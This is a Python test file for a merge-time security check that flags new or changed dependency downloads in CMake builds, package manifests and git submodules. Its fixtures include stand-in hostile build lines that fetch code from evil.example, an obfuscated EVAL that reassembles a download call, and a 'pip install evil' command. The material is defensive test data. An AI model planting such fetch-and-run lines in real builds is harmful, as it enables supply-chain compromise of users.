"""Review 4, finding D-8 (FR-RL-01): the forms of outside code that are no manifest the merge check knew, over real git commits.

What the check trusts: the control plane's repository for "which bytes has this commit", nothing else. Everything in the two trees is
written by the candidate (or was accepted before it), so a form the reader cannot take apart is refused."""
from __future__ import annotations

import subprocess
from types import SimpleNamespace

import pytest

from asmh.core.api import ValidationError
from asmh.sched.integration import worker as W
from asmh.sched.integration.githost import GitHost
from asmh.security.api import candidate_outside_code

SHA = "1" * 40
IMPORT = """set(dep_root "${top_SOURCE_DIR}/.cache")
function(import_dependency NAME REPO COMMIT)
  set(zip_url "https://github.com/${REPO}/archive/${COMMIT}.zip")
  file(DOWNLOAD "${zip_url}" "${dep_root}/archive.zip")
endfunction()
"""
# a repository that already downloads: directly, through a function of its own, and with FetchContent
OLD = {
    "CMakeLists.txt": """cmake_minimum_required(VERSION 3.14) # comment ( with a bracket
project(top VERSION 1.0.0)
#[[ a block ( comment ]]
option(ALLOW_DOWNLOADS "x" OFF)
set(SOURCES a.cpp b.cpp)
add_library(top ${SOURCES})
include(cmake/import.cmake)
include(FetchContent)
set(FMT_TAG 10.0.0)
FetchContent_Declare(fmt GIT_REPOSITORY https://github.com/fmtlib/fmt GIT_TAG ${FMT_TAG})
if(ALLOW_DOWNLOADS)
  import_dependency(data acme/data abc123)
endif()
""",
    "cmake/import.cmake": IMPORT, "a.cpp": "int a;", "package.json": "{}", "docs/readme.md": "x"}


@pytest.fixture
def repo(tmp_path):
    d = tmp_path / "r"

    def git(*a):
        return subprocess.run(["git", "-C", str(d), "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a], check=True,
                              capture_output=True, text=True).stdout.strip()

    def commit(files, links=(), modules=()):
        for name, text in files.items():
            p = d / name
            if text is None:
                p.unlink()
                continue
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        for name, to in dict(links).items():
            (d / name).unlink(missing_ok=True)
            (d / name).symlink_to(to)
        git("add", "-A")
        for name, sha in dict(modules).items():
            (d / name).mkdir(parents=True, exist_ok=True)
            git("update-index", "--add", "--cacheinfo", f"160000,{sha},{name}")
        git("commit", "-qm", "c", "--allow-empty")
        return git("rev-parse", "HEAD")
    d.mkdir()
    git("init", "-q", "-b", "main")
    return SimpleNamespace(commit=commit, git=git, host=GitHost(d))


def found(repo, old, new, **kw):
    base = repo.commit(old, **{k[4:]: v for k, v in kw.items() if k.startswith("old_")})
    return candidate_outside_code(repo.host, base, repo.commit(new, **{k: v for k, v in kw.items() if not k.startswith("old_")}))


def edit(name, old, new):
    assert OLD[name].count(old) == 1
    return {name: OLD[name].replace(old, new)}


@pytest.mark.parametrize("change", [
    {}, {"a.cpp": "int a, b;"}, {"package.json": '{"x": 1}'},                       # package.json: the older check's, not named twice
    edit("CMakeLists.txt", "a.cpp b.cpp", "a.cpp b.cpp c.cpp"),
    edit("CMakeLists.txt", "1.0.0)\n#", "1.1.0)\n#"),
    edit("CMakeLists.txt", "add_library(top", "add_executable(t t.cpp)\nadd_test(NAME t COMMAND t --go install)\nset(REPO x)\nadd_library(top"),
    {"tests/CMakeLists.txt": "add_custom_command(OUTPUT x COMMAND python gen.py)\n", "cmake/more.cmake": "function(f A)\n  message(${A})\nendfunction()\n"},
    edit("CMakeLists.txt", "FetchContent_Declare(fmt GIT_REPOSITORY https://github.com/fmtlib/fmt GIT_TAG ${FMT_TAG})\n", ""),
    {"cmake/import.cmake": None, **edit("CMakeLists.txt", "  import_dependency(data acme/data abc123)\n", "")},
    {"CMakeLists.txt": None, "cmake/import.cmake": None}], ids=range(10))
def test_a_repository_that_already_downloads_keeps_changing_everything_else(repo, change):
    assert found(repo, OLD, change) == []


@pytest.mark.parametrize("change, said", [
    (edit("CMakeLists.txt", "include(FetchContent)", "include(FetchContent)\nfetchcontent_declare(evil URL https://evil.example/e.tgz)"), "evil.example"),
    (edit("CMakeLists.txt", "FMT_TAG 10.0.0", "FMT_TAG main"), "FMT_TAG main"),                       # what an old download reads
    (edit("CMakeLists.txt", "set(FMT_TAG 10.0.0)", "set(T main)\nset(FMT_TAG ${T})"), "set(T main)"),
    (edit("CMakeLists.txt", "set(FMT_TAG 10.0.0)\n", ""), "FMT_TAG 10.0.0"),                           # left out: set from outside
    (edit("CMakeLists.txt", "abc123", "def456"), "def456"),                                            # a call of the tree's own function
    ({"tests/CMakeLists.txt": "IMPORT_DEPENDENCY(more evil/more 1)\n"}, "evil/more"),
    (edit("cmake/import.cmake", "https://github.com", "https://evil.example"), "evil.example"),         # the body of that function
    (edit("cmake/import.cmake", "${top_SOURCE_DIR}/.cache", "/elsewhere"), "elsewhere"),
    ({"tests/CMakeLists.txt": "function(a)\n import_dependency(${ARGN})\nendfunction()\nfunction(b)\n a(${ARGN})\nendfunction()\nb(x evil/x 1)\n"}, "b(x evil/x 1)"),
    ({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": "set(M DOWNLOAD)\nfile(${M} https://evil.example/x x)"}, "evil.example"),
    ({"cmake/x.cmake": "ExternalProject_Add(evil URL https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake": 'CPMAddPackage("gh:evil/x@1")'}, "gh:evil/x@1"),
    ({"cmake/x.cmake": 'cmake_language(EVAL CODE "file(DOWN" "LOAD x y)")'}, "cmake_language"),
    ({"cmake/x.cmake": "execute_process(COMMAND ${GIT_EXECUTABLE} clone https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake": "execute_process(COMMAND python -m pip install evil)"}, "pip install evil"),
    ({"cmake/x.cmake": "add_custom_target(x COMMAND loader https://evil.example/x)"}, "evil.example"),
    ({"cmake/x.cmake.in": "FetchContent_Declare(evil URL https://evil.example/x)"}, "evil.example"),
    ({"CMakelists.TXT": "FetchContent_Declare(evil URL https://evil.example/x)"}, "evil.example"),
    ({"tools/more.txt": "FetchContent_Declare(evil URL https://evil.example/x)", "tests/CMakeLists.txt": "include(${X}/tools/more.txt)"}, "evil.example"),
    ({"CMakePresets.json": '{"configurePresets": [{"cacheVariables": {\n"FMT_TAG": "main"\n}}]}'}, "FMT_TAG"),
    ({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x"}, "cannot be read"),
    ({"cmake/x.cmake": 'set(A "never closed)'}, "cannot be read"),
    ({"cmake/x.cmake": "# x\n" * 300_000}, "cannot be read"),
])
def test_a_new_or_changed_download_of_a_cmake_build_is_named(repo, change, said):
    assert said in " | ".join(found(repo, OLD, change))


def test_a_cmake_file_that_became_a_link_is_named(repo):
    assert "it is a link" in str(found(repo, OLD, {}, links={"cmake/import.cmake": "../docs/readme.md"}))


@pytest.mark.parametrize("name", ["Package.json", "Requirements.txt", "requirements.TXT", "PYPROJECT.toml", "Asmh.Deps.json", "sub/cargo.toml", "gemfile",
                                  "X.CsProj", "package.swift", "MODULE.bazel", "subprojects/zlib.wrap", ".cargo/config.toml", "gradle/libs.versions.toml",
                                  "Directory.Packages.props", "bun.lock", ".npmrc", "pip.conf", "flake.lock"])
def test_a_manifest_under_another_name_is_named_when_it_is_new_or_changed_only(repo, name):
    assert found(repo, OLD, {name: "evil"}) and candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD"), repo.commit({"a.cpp": "int z;"})) == []
    assert name in str(candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD"), repo.commit({name: "evil 2"})))


def test_a_submodule_is_named_when_it_is_new_or_moves_to_another_commit_only(repo):
    base = repo.commit(OLD)
    gm = '[submodule "e"]\n\tpath = e\n\turl = https://evil.example/e\n'
    added = repo.commit({".gitmodules": gm}, modules={"e": SHA})
    assert [x.split(":")[0] for x in candidate_outside_code(repo.host, base, added)] == [".gitmodules", "e"]
    assert candidate_outside_code(repo.host, base, repo.commit({}, modules={"e": SHA}))
    same = repo.commit({"a.cpp": "int q;"}, modules={"e": SHA})
    assert candidate_outside_code(repo.host, added, same) == []
    assert "e: a submodule" in str(candidate_outside_code(repo.host, same, repo.commit({}, modules={"e": "2" * 40})))
    url = repo.commit({".gitmodules": gm.replace("evil.example", "other.example")}, modules={"e": "2" * 40})
    assert ".gitmodules" in str(candidate_outside_code(repo.host, repo.git("rev-parse", "HEAD~1"), url))
    assert candidate_outside_code(repo.host, url, repo.commit({".gitmodules": None})) == []          # taken away


def test_only_what_the_candidate_changed_counts_when_the_target_moved_on(repo):
    base = repo.commit(OLD)
    repo.git("checkout", "-qb", "cand")
    cand = repo.commit({"a.cpp": "int c;"})
    repo.git("checkout", "-q", "main")
    target = repo.commit({"cmake/x.cmake": "file(DOWNLOAD https://ok.example/x x)"})
    assert base != target and candidate_outside_code(repo.host, target, cand) == []


def test_the_merge_check_refuses_what_is_found_and_what_cannot_be_read(repo, monkeypatch):
    base = repo.commit(OLD)
    cand = repo.commit({"cmake/x.cmake": "file(DOWNLOAD https://evil.example/x x)"})
    monkeypatch.setattr(W, "_task", lambda engine, tid: SimpleNamespace(
        state="VERIFIED", data={"project_id": "prj_1", "verification_job": {"by": "asmh-verification-controller", "candidate": cand}}))

    def undeclared(host, port=candidate_outside_code):
        return W.merge_checks(None, evidence_store_of=lambda p: None, evidence_status=lambda *a, **k: "CURRENT", current_versions_of=lambda p, d: None,
                              policy_allows=lambda a, b: True, policy_version=lambda: "1", host_of=lambda pid: host,
                              outside_code_of=port).undeclared_dependencies("tsk_1")
    repo.git("branch", "-f", "side", base)
    host = SimpleNamespace(**{n: getattr(repo.host, n) for n in ("changed_paths", "merge_base", "entries", "blobs")}, head=lambda b: base)
    assert "evil.example" in str(undeclared(host)) and undeclared(host, None) == []

    def unreadable(oids):
        raise ValidationError("object is not a readable blob")
    host.blobs = unreadable
    assert undeclared(host)[0].code == W.CHECK_ERROR if hasattr(undeclared(host)[0], "code") else "fail closed" in str(undeclared(host))
